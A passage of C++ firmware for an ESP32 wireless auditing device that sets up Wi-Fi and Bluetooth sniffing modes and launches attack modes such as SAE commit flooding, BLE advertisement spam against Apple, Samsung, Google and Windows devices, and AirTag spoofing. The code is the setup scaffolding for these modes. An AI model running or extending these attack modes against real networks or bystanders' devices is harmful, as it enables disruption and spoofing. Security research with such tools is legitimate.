  if (scan_mode == WIFI_SCAN_AP)
    startPcap("beacon");
  else if (scan_mode == WIFI_SCAN_WAR_DRIVE) {
    #ifdef HAS_GPS
      if (gps_obj.getGpsModuleStatus()) {
        startLog("wardrive");
        buffer_obj.append(this->header_line);
        this->openPoiFile();
      } else {
        return;
      }
    #else
      return;
    #endif
  }

  this->setLEDMode(MODE_SNIFF);
  
  #ifdef HAS_SCREEN
    this->setupScanDisplayArea(TFT_WHITE, color);
    #ifdef HAS_FULL_SCREEN
      display_obj.tft.fillRect(0,16,SCREEN_WIDTH,16, color);
      if (scan_mode == WIFI_SCAN_AP)
        display_obj.tft.drawCentreString(text_table4[38],SCREEN_WIDTH / 2,16,2);
      else if (scan_mode == WIFI_SCAN_WAR_DRIVE) {
        for (int i = 0; i < mac_history_len; ++i)
          memset(mac_history[i].bytes, 0, sizeof(mac_history[i].bytes));
        display_obj.tft.drawCentreString("Wardrive", SCREEN_WIDTH / 2, 16, 2);
      }
      #ifdef HAS_ILI9341
        if (scan_mode != WIFI_SCAN_AP)
          display_obj.touchToExit();
      #endif
    #endif
    display_obj.tft.setTextColor(TFT_GREEN, TFT_BLACK);
    if (scan_mode != WIFI_SCAN_WAR_DRIVE) {
      display_obj.tftDrawChannelScaleButtons(set_channel, false);
      display_obj.tftDrawExitScaleButtons(false);
      display_obj.tftDrawChanHopButton(false, settings_obj.loadSetting<bool>("ChanHop"));
    }
    //}
  #endif

  if (scan_mode != WIFI_SCAN_WAR_DRIVE) {
  
    esp_wifi_init(&cfg2);
    #ifdef HAS_IDF_3
      esp_wifi_set_country(&country);
      esp_event_loop_create_default();
    #endif
    this->setWiFiMode(WIFI_MODE_NULL, beaconSnifferCallback);
    this->changeChannel(this->set_channel);
  }
  this->wifi_initialized = true;
  initTime = millis();
}

void WiFiScan::startWardriverWiFi() {
  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
}


void WiFiScan::RunRawScan(uint8_t scan_mode, uint16_t color) {
  if (scan_mode != WIFI_SCAN_SIG_STREN)
    startPcap("raw");

  this->setLEDMode(MODE_SNIFF);
  
  #ifdef HAS_SCREEN
    this->setupScanDisplayArea(TFT_WHITE, color);
    #ifdef HAS_FULL_SCREEN
      display_obj.tft.fillRect(0,16,SCREEN_WIDTH,16, color);
      if (scan_mode != WIFI_SCAN_SIG_STREN) {
        display_obj.tft.setTextColor(TFT_BLACK, color);
        display_obj.tft.drawCentreString(text_table1[58],SCREEN_WIDTH / 2,16,2);
      }
      else {
        display_obj.tft.setTextColor(TFT_BLACK, color);
        display_obj.tft.drawCentreString("Fox Hunt", SCREEN_WIDTH / 2, 16, 2);
      }
    #endif
    display_obj.tft.setTextColor(TFT_GREEN, TFT_BLACK);


    #ifdef HAS_ILI9341
      if ((scan_mode == WIFI_SCAN_RAW_CAPTURE) ||
          (scan_mode == WIFI_SCAN_SIG_STREN)) {
        display_obj.tft.setFreeFont(NULL);
        display_obj.tft.setTextSize(1);
        display_obj.tft.setTextColor(TFT_GREEN, TFT_BLACK);
        if (scan_mode == WIFI_SCAN_RAW_CAPTURE) {
          display_obj.tftDrawChannelScaleButtons(set_channel, false);
          display_obj.tftDrawExitScaleButtons(false);
          display_obj.tftDrawChanHopButton(false, settings_obj.loadSetting<bool>("ChanHop"));
        }
      }
    #endif
  #endif
  
  esp_wifi_init(&cfg2);
  #ifdef HAS_IDF_3
    esp_wifi_set_country(&country);
    esp_event_loop_create_default();
  #endif
  this->setWiFiMode(WIFI_MODE_NULL, beaconSnifferCallback);
  this->changeChannel(this->set_channel);
  this->wifi_initialized = true;
  initTime = millis();
}

void WiFiScan::RunDeauthScan(uint8_t scan_mode, uint16_t color) {
  startPcap("deauth");

  this->setLEDMode(MODE_SNIFF);
  
  #ifdef HAS_SCREEN
    this->setupScanDisplayArea(TFT_BLACK, color);
    #ifdef HAS_FULL_SCREEN
      display_obj.tft.fillRect(0,16,SCREEN_WIDTH,16, color);
      display_obj.tft.drawCentreString(text_table4[39],SCREEN_WIDTH / 2,16,2);
    #endif
    display_obj.tft.setTextColor(TFT_RED, TFT_BLACK);

    display_obj.tftDrawChannelScaleButtons(set_channel, false);
    display_obj.tftDrawExitScaleButtons(false);
    display_obj.tftDrawChanHopButton(false, settings_obj.loadSetting<bool>("ChanHop"));
  #endif
  
  esp_wifi_init(&cfg2);
  #ifdef HAS_IDF_3
    esp_wifi_set_country(&country);
    esp_event_loop_create_default();
  #endif
  esp_wifi_set_ps(WIFI_PS_NONE);
  this->setWiFiMode(WIFI_MODE_NULL, beaconSnifferCallback);
  this->changeChannel(this->set_channel);
  this->wifi_initialized = true;
  initTime = millis();
}

void WiFiScan::RunSAEScan(uint8_t scan_mode, uint16_t color) {
  const bool is_guzzler = (scan_mode == WIFI_ATTACK_COOKIE_GUZZLER);
  if (scan_mode == WIFI_SCAN_SAE_COMMIT)
    this->startPcap("sae_commit");
  else if ((scan_mode != WIFI_ATTACK_SAE_COMMIT) && !is_guzzler)
    return;

  this->setLEDMode(MODE_SNIFF);
  
  #ifdef HAS_SCREEN
    this->setupScanDisplayArea(TFT_BLACK, color);
    #ifdef HAS_FULL_SCREEN
      display_obj.tft.fillRect(0,16,SCREEN_WIDTH,16, color);
      display_obj.tft.drawCentreString(is_guzzler ? F("Cookie Guzzler") : F("SAE Commit"),SCREEN_WIDTH / 2,16,2);
    #endif
    // Cookie Guzzler owns exit via its dedicated Exit button, so skip the
    // "Touch to exit" banner for it (SAE Commit keeps the touch-to-exit bar).
    this->prepareScanStage(TFT_GREEN, TFT_BLACK, !is_guzzler);
    if (is_guzzler) {
      // Same touch "-" / "+" / Exit buttons as the beacon/packet-monitor
      // views; here "-" and "+" step the TX rate instead of the channel.
      display_obj.tftDrawChannelScaleButtons(set_channel, false);
      display_obj.tftDrawExitScaleButtons(false);
    }
  #endif

  if ((scan_mode == WIFI_ATTACK_SAE_COMMIT) || is_guzzler)
    this->initMbedtls();

  if (is_guzzler) {
    // Fresh audit: zero per-target metrics and global SAE counters
    extern LinkedList<AccessPoint>* access_points;
    for (int i = 0; i < access_points->size(); i++) {
      AccessPoint ap = access_points->get(i);
      ap.guz_tx = 0;
      ap.guz_rx = 0;
      ap.guz_burst = 0;
      ap.guz_last_ms = 0;
      memset(ap.guz_src, 0, sizeof(ap.guz_src));
      access_points->set(i, ap);
    }
    this->data_frames = 0;
    this->mgmt_frames = 0;
    this->guz_last_serial_ms = 0;
    this->guz_prev_total_tx = 0;
    this->guz_measured_rate = 0;
    this->guz_rate = CookieGuzzler::clamp_rate(this->guz_rate);
  }

  if ((scan_mode != WIFI_ATTACK_SAE_COMMIT) && !is_guzzler)
    esp_wifi_init(&cfg2);
  else
    esp_wifi_init(&cfg);
  #ifdef HAS_IDF_3
    esp_wifi_set_country(&country);
    esp_event_loop_create_default();
  #endif
  if ((scan_mode != WIFI_ATTACK_SAE_COMMIT) && !is_guzzler)
    this->setWiFiMode(WIFI_MODE_NULL, beaconSnifferCallback);
  else
    this->setWiFiMode(WIFI_MODE_STA, beaconSnifferCallback);
  this->changeChannel(this->set_channel);
  this->wifi_initialized = true;
  initTime = millis();
}

bool WiFiScan::throwThatShitInACircle() {
  esp_err_t err;
  wifi_config_t conf = {};
  #ifndef HAS_DUAL_BAND
    err = esp_wifi_set_protocol(WIFI_IF_AP, WIFI_PROTOCOL_11B | WIFI_PROTOCOL_11G | WIFI_PROTOCOL_11N | WIFI_PROTOCOL_LR);
  #else
    wifi_protocols_t p = {
      .ghz_2g = WIFI_PROTOCOL_11B | WIFI_PROTOCOL_11G | WIFI_PROTOCOL_11N | WIFI_PROTOCOL_LR,
      .ghz_5g = WIFI_PROTOCOL_11A | WIFI_PROTOCOL_11N | WIFI_PROTOCOL_11AC | WIFI_PROTOCOL_11AX,
    };

    err = esp_wifi_set_protocols(WIFI_IF_AP, &p);
  #endif

  if (err != ESP_OK) {
    Serial.print(F("AP protocol set error: err=0x"));
    Serial.println(err, HEX);
    return false;
  }

  err = esp_wifi_get_config((wifi_interface_t)WIFI_IF_AP, &conf);
  if (err != ESP_OK) {
    Serial.print(F("AP config get error: err=0x"));
    Serial.println(err, HEX);
    return false;
  }
  conf.ap.ssid[0] = '\0';
  conf.ap.ssid_len = 0;
  conf.ap.channel = this->set_channel;
  conf.ap.ssid_hidden = 1;
  conf.ap.max_connection = 0;
  conf.ap.beacon_interval = 60000;

  err = esp_wifi_set_config((wifi_interface_t)WIFI_IF_AP, &conf);
  if (err != 0)
  {
    Serial.print(F("AP config set error, Maurauder SSID might visible : err=0x"));
    Serial.println(err, HEX);
    return false;
  }
  return true;
}

// Function for running probe request scan
void WiFiScan::RunProbeScan(uint8_t scan_mode, uint16_t color) {
  if (scan_mode == WIFI_SCAN_PROBE)
    probe_req_ssids->clear();

  if (scan_mode == WIFI_SCAN_PROBE)
    startPcap("probe");
  else if (scan_mode == BT_SCAN_FLOCK)
    startPcap("flock");
  else if (scan_mode == WIFI_SCAN_DETECT_FOLLOW)
    startPcap("mac_track");

  this->setLEDMode(MODE_SNIFF);
  
  #ifdef HAS_SCREEN
    this->setupScanDisplayArea(TFT_BLACK, color);
    #ifdef HAS_FULL_SCREEN
      display_obj.tft.fillRect(0,16,SCREEN_WIDTH,16, color);
      if (scan_mode == WIFI_SCAN_PROBE)
        display_obj.tft.drawCentreString(text_table4[40],SCREEN_WIDTH / 2,16,2);
      else if (scan_mode == WIFI_SCAN_DETECT_FOLLOW) 
        display_obj.tft.drawCentreString("MAC Monitor",SCREEN_WIDTH / 2,16,2);
      else {
        display_obj.tft.drawCentreString("Flock Sniff",SCREEN_WIDTH / 2,16,2);
      }
    #endif
    #ifdef HAS_ILI9341
      if ((scan_mode != WIFI_SCAN_PROBE) &&
          (scan_mode != BT_SCAN_FLOCK))
        display_obj.touchToExit();
    #endif
    display_obj.tft.setTextColor(TFT_GREEN, TFT_BLACK);
    if (scan_mode != WIFI_SCAN_DETECT_FOLLOW) {
      display_obj.tftDrawChannelScaleButtons(set_channel, false);
      display_obj.tftDrawExitScaleButtons(false);
      display_obj.tftDrawChanHopButton(false, settings_obj.loadSetting<bool>("ChanHop"));
    }
    //}
  #endif
  
  esp_wifi_init(&cfg2);
  #ifdef HAS_IDF_3
    esp_wifi_set_country(&country);
    esp_event_loop_create_default();
  #endif
  if (scan_mode != BT_SCAN_FLOCK)
    this->setWiFiMode(WIFI_MODE_NULL, beaconSnifferCallback);
  else {
    this->throwThatShitInACircle();
    this->setWiFiMode(WIFI_MODE_AP, beaconSnifferCallback);
  }
  this->changeChannel(this->set_channel);
  this->wifi_initialized = true;
  initTime = millis();
}

void WiFiScan::RunFindMyLive(uint8_t scan_mode, uint16_t color) {
  #ifdef HAS_BT
    #ifdef HAS_SCREEN
      this->setupScanDisplayArea(TFT_BLACK, color);
      #ifdef HAS_FULL_SCREEN
        display_obj.tft.fillRect(0,16,SCREEN_WIDTH,16, color);
        display_obj.tft.drawCentreString("Find My Live",SCREEN_WIDTH / 2,16,2);
      #endif
      #ifdef HAS_ILI9341
        display_obj.touchToExit();
      #endif
      display_obj.tft.setTextColor(TFT_GREEN, TFT_BLACK);
    #endif

    this->setLEDMode(MODE_ATTACK);
  #endif
}

void WiFiScan::RunSourApple(uint8_t scan_mode, uint16_t color) {
  #ifdef HAS_BT
    NimBLEDevice::init("");

    #ifdef HAS_NIMBLE_2
      if (!NimBLEDevice::setPower(20))
        Serial.println("Failed to set NimBLE output power");
    #endif
    NimBLEServer *pServer = NimBLEDevice::createServer();

    pAdvertising = pServer->getAdvertising();

    #ifdef HAS_SCREEN
      this->setupScanDisplayArea(TFT_BLACK, color);
      #ifdef HAS_FULL_SCREEN
        display_obj.tft.fillRect(0,16,SCREEN_WIDTH,16, color);
        if (scan_mode == BT_ATTACK_SOUR_APPLE)display_obj.tft.drawCentreString("Sour Apple",SCREEN_WIDTH / 2,16,2);
        else if (scan_mode == BT_ATTACK_APPLE_JUICE) display_obj.tft.drawCentreString("Apple Juice",SCREEN_WIDTH / 2,16,2);
      #endif
      #ifdef HAS_ILI9341
        display_obj.touchToExit();
      #endif
      display_obj.tft.setTextColor(TFT_GREEN, TFT_BLACK);
    #endif

    this->setLEDMode(MODE_SNIFF);

  #endif
}

void WiFiScan::RunSwiftpairSpam(uint8_t scan_mode, uint16_t color) {
  #ifdef HAS_BT
    #ifdef HAS_SCREEN
      this->setupScanDisplayArea(TFT_BLACK, color);
      #ifdef HAS_FULL_SCREEN
        display_obj.tft.fillRect(0,16,SCREEN_WIDTH,16, color);
        if (scan_mode == BT_ATTACK_SWIFTPAIR_SPAM)
          display_obj.tft.drawCentreString("Swiftpair Spam",SCREEN_WIDTH / 2,16,2);
        else if (scan_mode == BT_ATTACK_SPAM_ALL)
          display_obj.tft.drawCentreString("BLE Spam All",SCREEN_WIDTH / 2,16,2);
        else if (scan_mode == BT_ATTACK_SAMSUNG_SPAM)
          display_obj.tft.drawCentreString("BLE Spam Samsung",SCREEN_WIDTH / 2,16,2);
        else if (scan_mode == BT_ATTACK_GOOGLE_SPAM)
          display_obj.tft.drawCentreString("BLE Spam Google",SCREEN_WIDTH / 2,16,2);
        else if (scan_mode == BT_ATTACK_FLIPPER_SPAM)
          display_obj.tft.drawCentreString("BLE Spam Flipper", SCREEN_WIDTH / 2, 16, 2);
        else if (scan_mode == BT_SPOOF_AIRTAG)
          display_obj.tft.drawCentreString("BLE Spoof Airtag", SCREEN_WIDTH / 2, 16, 2);
        #ifdef HAS_ILI9341
          display_obj.touchToExit();
        #endif
      #endif
      display_obj.tft.setTextColor(TFT_GREEN, TFT_BLACK);
    #endif

    this->setLEDMode(MODE_ATTACK);
  #endif
}

// Function to start running any BLE scan
void WiFiScan::RunBluetoothScan(uint8_t scan_mode, uint16_t color) {
  #ifdef HAS_BT
    #ifdef HAS_SCREEN
      display_obj.print_delay_1 = 50;
      display_obj.print_delay_2 = 20;
    #endif

    if ((scan_mode == BT_SCAN_FLOCK) ||
        (scan_mode == WIFI_SCAN_WAR_DRIVE) ||
        (scan_mode == WIFI_SCAN_DETECT_FOLLOW) ||
        (scan_mode == BT_SCAN_SIMPLE) ||
        (scan_mode == BT_SCAN_SIMPLE_TWO) ||
        (scan_mode == BT_SCAN_ANALYZER) ||
        (scan_mode == BT_SCAN_RAYBAN))
      NimBLEDevice::setScanDuplicateCacheSize(0);
    else {
      NimBLEDevice::setScanFilterMode(CONFIG_BTDM_SCAN_DUPL_TYPE_DEVICE);
      NimBLEDevice::setScanDuplicateCacheSize(NIMBLE_DUPLICATE_CACHE_SIZE);
    }


    NimBLEDevice::init("");
    pBLEScan = NimBLEDevice::getScan(); //create new scan
    if ((scan_mode == BT_SCAN_ALL) ||
        (scan_mode == BT_SCAN_IBEACON) ||
        (scan_mode == BT_SCAN_FOX_HUNT) ||
        (scan_mode == BT_SCAN_RAYBAN) ||
        (scan_mode == BT_SCAN_AIRTAG) ||
        (scan_mode == BT_SCAN_AIRTAG_MON) ||
        (scan_mode == BT_SCAN_FLIPPER) ||
        (scan_mode == BT_SCAN_FLOCK) ||
        (scan_mode == BT_SCAN_SIMPLE) ||
        (scan_mode == BT_SCAN_SIMPLE_TWO))
    {

      #ifdef HAS_SCREEN
        this->setupScanDisplayArea(TFT_BLACK, color);
        #ifdef HAS_FULL_SCREEN
          display_obj.tft.fillRect(0,16,SCREEN_WIDTH,16, color);
          if (scan_mode == BT_SCAN_ALL)
            display_obj.tft.drawCentreString(text_table4[41],SCREEN_WIDTH / 2,16,2);
          else if (scan_mode == BT_SCAN_IBEACON)
            display_obj.tft.drawCentreString("iBeacon Sniff",SCREEN_WIDTH / 2,16,2);
          else if (scan_mode == BT_SCAN_FOX_HUNT)
            display_obj.tft.drawCentreString("Fox Hunt",SCREEN_WIDTH / 2,16,2);
          else if (scan_mode == BT_SCAN_AIRTAG)
            display_obj.tft.drawCentreString("FindMy Sniff",SCREEN_WIDTH / 2,16,2);
          else if (scan_mode == BT_SCAN_AIRTAG_MON)
            display_obj.tft.drawCentreString("FindMy Monitor",SCREEN_WIDTH / 2,16,2);
          else if (scan_mode == BT_SCAN_FLIPPER)
            display_obj.tft.drawCentreString("Flipper Sniff", SCREEN_WIDTH / 2, 16, 2);
          else if (scan_mode == BT_SCAN_FLOCK)
            display_obj.tft.drawCentreString("Flock Sniff", SCREEN_WIDTH / 2, 16, 2);
          else if (scan_mode == BT_SCAN_SIMPLE)
            display_obj.tft.drawCentreString("Simple Sniff", SCREEN_WIDTH / 2, 16, 2);
          else if (scan_mode == BT_SCAN_SIMPLE_TWO)
            display_obj.tft.drawCentreString("Simple Sniff 2", SCREEN_WIDTH / 2, 16, 2);
          else if (scan_mode == BT_SCAN_RAYBAN)
            display_obj.tft.drawCentreString("Meta Detect",SCREEN_WIDTH / 2, 16, 2);
          #ifdef HAS_ILI9341
            if (scan_mode != BT_SCAN_FLOCK)
              display_obj.touchToExit();
          #endif
        #endif
        display_obj.tft.setTextColor(TFT_CYAN, TFT_BLACK);
      #endif
      if ((scan_mode == BT_SCAN_ALL) || (scan_mode == BT_SCAN_IBEACON)) {
        this->clearList(CLEAR_BLE);
        #ifndef HAS_NIMBLE_2
          pBLEScan->setAdvertisedDeviceCallbacks(&bluetoothScanCallbacks, true);
        #else
          pBLEScan->setScanCallbacks(&bluetoothScanCallbacks, true);
        #endif
      }
      else if (scan_mode == BT_SCAN_FOX_HUNT) {
        #ifndef HAS_NIMBLE_2
          pBLEScan->setAdvertisedDeviceCallbacks(&bluetoothScanCallbacks, true);
        #else
          pBLEScan->setScanCallbacks(&bluetoothScanCallbacks, true);
        #endif
      }
      else if ((scan_mode == BT_SCAN_FLIPPER) ||
                (scan_mode == BT_SCAN_RAYBAN) ||
                (scan_mode == BT_SCAN_FLOCK) ||
                (scan_mode == BT_SCAN_SIMPLE) ||
                (scan_mode == BT_SCAN_AIRTAG) ||
                (scan_mode == BT_SCAN_AIRTAG_MON) ||
                (scan_mode == BT_SCAN_SIMPLE_TWO)) {
        if (scan_mode == BT_SCAN_FLIPPER)
          this->clearList(CLEAR_FLIP);
        if ((scan_mode == BT_SCAN_AIRTAG) || (scan_mode == BT_SCAN_AIRTAG_MON))
          this->clearList(CLEAR_AT);

        #ifndef HAS_NIMBLE_2
          pBLEScan->setAdvertisedDeviceCallbacks(&bluetoothScanCallbacks, true);
        #else
          pBLEScan->setScanCallbacks(&bluetoothScanCallbacks, true);
        #endif
      }
    }
    else if (scan_mode == BT_SCAN_SKIMMERS) {
      #ifdef HAS_SCREEN
        display_obj.TOP_FIXED_AREA_2 = 160;
        display_obj.tteBar = true;
        display_obj.tft.fillRect(0, 16, TFT_WIDTH, TFT_HEIGHT - 16, TFT_DARKGREY);
        display_obj.tft.setTextWrap(false);
        display_obj.tft.setTextColor(TFT_BLACK, color);
        display_obj.tft.fillRect(0,16,SCREEN_WIDTH,16, color);
        display_obj.tft.drawCentreString(text_table4[42],SCREEN_WIDTH / 2,16,2);
        display_obj.twoPartDisplay(text_table4[43]);
        display_obj.tft.setTextColor(TFT_BLACK, TFT_DARKGREY);
		display_obj.tft.setFreeFont(NULL);
      #endif
      #ifndef HAS_NIMBLE_2
        pBLEScan->setAdvertisedDeviceCallbacks(&bluetoothScanCallbacks, false);
      #else
        pBLEScan->setScanCallbacks(&bluetoothScanCallbacks, false);
      #endif
    }
    else if (scan_mode == BT_SCAN_ANALYZER) {
      #ifdef HAS_SCREEN
        this->setupScanDisplayArea(TFT_BLACK, color);
        #ifdef HAS_FULL_SCREEN
          display_obj.tft.fillRect(0,16,SCREEN_WIDTH,16, color);
          display_obj.tft.drawCentreString("Bluetooth Analyzer", SCREEN_WIDTH / 2, 16, 2);
          #ifdef HAS_ILI9341
            if (scan_mode != BT_SCAN_FLOCK)
              display_obj.touchToExit();
          #endif
        #endif
        display_obj.tft.setTextColor(TFT_CYAN, TFT_BLACK);
      #endif
      #ifndef HAS_NIMBLE_2
        pBLEScan->setAdvertisedDeviceCallbacks(&bluetoothScanCallbacks, false);
      #else
        pBLEScan->setScanCallbacks(&bluetoothScanCallbacks, false);
      #endif

    }
    else if ((scan_mode == WIFI_SCAN_WAR_DRIVE) ||
            (scan_mode == WIFI_SCAN_DETECT_FOLLOW)) {
      #ifndef HAS_NIMBLE_2
        pBLEScan->setAdvertisedDeviceCallbacks(&bluetoothScanCallbacks, true);
      #else
        pBLEScan->setScanCallbacks(&bluetoothScanCallbacks, true);
      #endif
    }
    pBLEScan->setActiveScan(true); //active scan uses more power, but get results faster
    pBLEScan->setInterval(50);
    pBLEScan->setWindow(30);  // less or equal setInterval value
    pBLEScan->setMaxResults(0);
    if ((scan_mode == BT_SCAN_RAYBAN) ||
        (scan_mode == WIFI_SCAN_WAR_DRIVE) ||
        (scan_mode == BT_SCAN_ANALYZER) ||
        (scan_mode == BT_SCAN_FLOCK) ||
        (scan_mode == BT_SCAN_SIMPLE) ||
        (scan_mode == BT_SCAN_SIMPLE_TWO))
      pBLEScan->setDuplicateFilter(false);
    if ((scan_mode != WIFI_SCAN_WAR_DRIVE) &&
        (scan_mode != WIFI_SCAN_DETECT_FOLLOW)) {
      pBLEScan->start(0, scanCompleteCB, false);
    }
    this->ble_initialized = true;

    this->setLEDMode(MODE_SNIFF);

    initTime = millis();
  #endif
}

void WiFiScan::setupRemoteIdBle() {
  #ifdef HAS_BT
    NimBLEDevice::setScanFilterMode(CONFIG_BTDM_SCAN_DUPL_TYPE_DEVICE);
    NimBLEDevice::setScanDuplicateCacheSize(0);
    NimBLEDevice::init("");
    pBLEScan = NimBLEDevice::getScan();
    #ifndef HAS_NIMBLE_2
      pBLEScan->setAdvertisedDeviceCallbacks(&bluetoothScanCallbacks, false);
    #else
      pBLEScan->setScanCallbacks(&bluetoothScanCallbacks, false);
    #endif
    pBLEScan->setActiveScan(false);
    // Avoid repeatedly masking Wi-Fi beacons sent at an 80 ms cadence.
    pBLEScan->setInterval(83);
    pBLEScan->setWindow(40);
    pBLEScan->setMaxResults(0);
    pBLEScan->setDuplicateFilter(false);
    #ifdef HAS_NIMBLE_2
      pBLEScan->start(0, false, false);
    #else
      pBLEScan->start(0, scanCompleteCB, false);
    #endif
    ble_initialized = true;
    ble_scanning = true;
  #endif
}

// Function that is called when BLE scan is completed
#ifdef HAS_BT
  void WiFiScan::scanCompleteCB(BLEScanResults scanResults) {
    //printf("Scan complete!\n");
    //printf("Found %d devices\n", scanResults.getCount());
    scanResults.dump();
  } // scanCompleteCB
#endif

// Function to extract MAC addr from a packet at given offset
void WiFiScan::getMAC(char *addr, uint8_t* data, uint16_t offset) {
  sprintf(addr, "%02x:%02x:%02x:%02x:%02x:%02x", data[offset+0], data[offset+1], data[offset+2], data[offset+3], data[offset+4], data[offset+5]);
}

void WiFiScan::getMAC(uint8_t* mac, const uint8_t* data, uint16_t offset) {
  for (int i = 0; i < 6; i++)
    mac[i] = data[offset + i];
}

int WiFiScan::checkMatchAP(char addr[], bool update_ap) {
  for (int i = 0; i < access_points->size(); i++) {
    bool mac_match = true;

    AccessPoint access_point = access_points->get(i);

    for (int x = 0; x < 6; x++) {
      if ((uint8_t)strtol(&addr[x * 3], NULL, 16) != access_point.bssid[x]) {
        mac_match = false;
        break;
      }
    }

    if ((mac_match) && (update_ap)) {
      access_point.packets += 1;
      access_points->set(i, access_point);
      return i;
    }
  }
  return -1;
}

String WiFiScan::extractManufacturer(const uint8_t* payload, size_t payload_len) {
  const int fixedHeaderSize = 36; // 802.11 mgmt header (24) + fixed fields (12)
  size_t pos = fixedHeaderSize;

  while (pos + 2 <= payload_len) {
    uint8_t tagNumber = payload[pos];
    uint8_t tagLength = payload[pos + 1];
    const size_t tagEnd = pos + 2 + tagLength;
    if (tagEnd > payload_len) break;

    // Check for vendor-specific IE (Tag number 221)
    if (tagNumber == 0xdd && tagLength >= 4) {
      const uint8_t* oui = &payload[pos + 2];
      
      // Check if OUI is 00:50:F2 (Microsoft WPS)
      if (oui[0] == 0x00 && oui[1] == 0x50 && oui[2] == 0xF2) {
        size_t wpsPos = pos + 6; // Skip: tag + len + OUI (2 + 1 + 3)
        const size_t end = tagEnd;

        // Iterate through WPS sub-TLVs
        while (wpsPos + 4 <= end) {
          uint16_t type = (payload[wpsPos] << 8) | payload[wpsPos + 1];
          uint16_t len = (payload[wpsPos + 2] << 8) | payload[wpsPos + 3];
          if (len > end - (wpsPos + 4)) break;

          if (type == 0x1021) { // Manufacturer
            char buffer[65]; // reasonable max
            int copyLen = len > 64 ? 64 : len;
            memcpy(buffer, &payload[wpsPos + 4], copyLen);
            buffer[copyLen] = '\0';
            return String(buffer);
          }

          wpsPos += 4 + len;
        }
      }
    }

    pos += 2 + tagLength;
  }

  return String(""); // not found
}

void WiFiScan::apSnifferCallbackFull(void* buf, wifi_promiscuous_pkt_type_t type) {  
  extern WiFiScan wifi_scan_obj;
  wifi_promiscuous_pkt_t *snifferPacket = (wifi_promiscuous_pkt_t*)buf;
  int len = snifferPacket->rx_ctrl.sig_len;

  bool mem_check = wifi_scan_obj.checkMem();

  String display_string = "";
  String essid = "";
  String bssid = "";

  char addr[] = "00:00:00:00:00:00";
  getMAC(addr, snifferPacket->payload, 10);

  if (type == WIFI_PKT_MGMT)
  {
    len -= 4;

    if ((wifi_scan_obj.currentScanMode == WIFI_SCAN_AP_STA) &&
        (snifferPacket->payload[0] == 0xC0) && (len >= 26)) {
      const uint16_t reason = snifferPacket->payload[24] |
                              (static_cast<uint16_t>(snifferPacket->payload[25]) << 8);
      recon_obj.queueDeauth(&snifferPacket->payload[10], &snifferPacket->payload[16],
                            snifferPacket->rx_ctrl.rssi,
                            snifferPacket->rx_ctrl.channel, reason);
    }

    if ((wifi_scan_obj.currentScanMode == WIFI_SCAN_AP_STA) &&
        (snifferPacket->payload[0] == 0x40) && (len > 26)) {
      const uint8_t name_length = snifferPacket->payload[25];
      if (name_length && (26 + name_length <= len)) {
        recon_obj.queueProbe(&snifferPacket->payload[10], snifferPacket->rx_ctrl.rssi,
                             snifferPacket->rx_ctrl.channel,
                             &snifferPacket->payload[26], name_length);
      }
    }

    // If we dont the buffer size is not 0, don't write or else we get CORRUPT_HEAP
    #ifdef HAS_SCREEN
      int buf = display_obj.display_buffer->size();
    #else
      int buf = 0;
    #endif

    bool wps = false;
    //bool wps = wifi_scan_obj.beaconHasWPS(snifferPacket->payload, len);

    // We got a probe resp. Check for WPS configs
    if (snifferPacket->payload[0] == 0x50) {

      int index = wifi_scan_obj.checkMatchAP(addr);
      if (index >= 0) {
        AccessPoint access_point = access_points->get(index);
        String man = wifi_scan_obj.extractManufacturer(snifferPacket->payload, len);
        if (!access_point.wps) {
        //new_ap.wps = true;
          access_point.man = man;
          access_points->set(index, access_point);
        }
      }
      //}
    }

    // We got an AP. Check if in list and add if not
    if ((snifferPacket->payload[0] == 0x80) && (buf == 0))
    {
      // Get security info
      uint8_t security_type = wifi_scan_obj.getSecurityType(snifferPacket->payload, len);
      
      #ifdef HAS_SCREEN
        if (!wps)
          display_string = GREEN_KEY;
        else
          display_string = RED_KEY;
      #endif

      int in_list = wifi_scan_obj.checkMatchAP(addr);

      if (in_list >= 0) {
        AccessPoint access_point = access_points->get(in_list);
        access_point.rssi = snifferPacket->rx_ctrl.rssi;
        access_point.channel = snifferPacket->rx_ctrl.channel;
        access_point.last_seen_ms = millis();
        access_points->set(in_list, access_point);
        recon_obj.queueRepeat('A', &snifferPacket->payload[10],
                              snifferPacket->rx_ctrl.rssi,
                              snifferPacket->rx_ctrl.channel);
      }

      if (in_list < 0) {
      
        Serial.print(snifferPacket->rx_ctrl.rssi);
        Serial.print(F(" Ch: "));
        Serial.print((String)snifferPacket->rx_ctrl.channel + " ");
        //Serial.print(F(" BSSID: "));
        Serial.print(addr);
        #ifdef HAS_SCREEN
          display_string.concat("#");
          display_string.concat(access_points->size());
          display_string.concat(" ");
        #endif
        #ifdef HAS_FULL_SCREEN
          display_string.concat(snifferPacket->rx_ctrl.rssi);
          display_string.concat(" ");
          display_string.concat(snifferPacket->rx_ctrl.channel);
          display_string.concat(" ");
        #endif

        Serial.print(F(" ESSID: "));
        if (snifferPacket->payload[37] <= 0)
          display_string.concat(screenMac(addr));
        else {
          for (int i = 0; i < snifferPacket->payload[37]; i++)
          {
            Serial.print((char)snifferPacket->payload[i + 38]);
            essid.concat((char)snifferPacket->payload[i + 38]);
          }
          display_string.concat(screenName(essid));
        }

        bssid.concat(addr);
  
        int temp_len = display_string.length();
        for (int i = 0; i < 50 - temp_len; i++)
        {
          display_string.concat(" ");
        }
  
        Serial.print(F(" "));

        #ifdef HAS_SCREEN
          if (!recon_obj.suppressScanUi())
            display_obj.queueLine(display_string);
        #endif
        
        if (essid == "") {
          essid = bssid;
          Serial.print(essid + " ");
        }

        if (wifi_scan_obj.checkMem(
                sizeof(AccessPoint) + sizeof(LinkedList<uint16_t>) + 128)) {

          AccessPoint ap;
          ap.essid = essid;
          ap.channel = snifferPacket->rx_ctrl.channel;
          ap.bssid[0] = snifferPacket->payload[10];
          ap.bssid[1] = snifferPacket->payload[11];
          ap.bssid[2] = snifferPacket->payload[12];
          ap.bssid[3] = snifferPacket->payload[13];
          ap.bssid[4] = snifferPacket->payload[14];
          ap.bssid[5] = snifferPacket->payload[15];
          ap.selected = false;
          ap.stations = new LinkedList<uint16_t>();
          ap.has_msg_1 = false;
          ap.has_msg_2 = false;
          ap.has_msg_3 = false;
          ap.has_msg_4 = false;
          
          ap.beacon[0] = snifferPacket->payload[34];
          ap.beacon[1] = snifferPacket->payload[35];

          for (int i = 0; i < 2; i++) {
            char hexCar[4];
            sprintf(hexCar, "%02X", ap.beacon[i]);
            Serial.print(hexCar);
            if ((i + 1) % 16 == 0)
              Serial.print(F("\n"));
            else
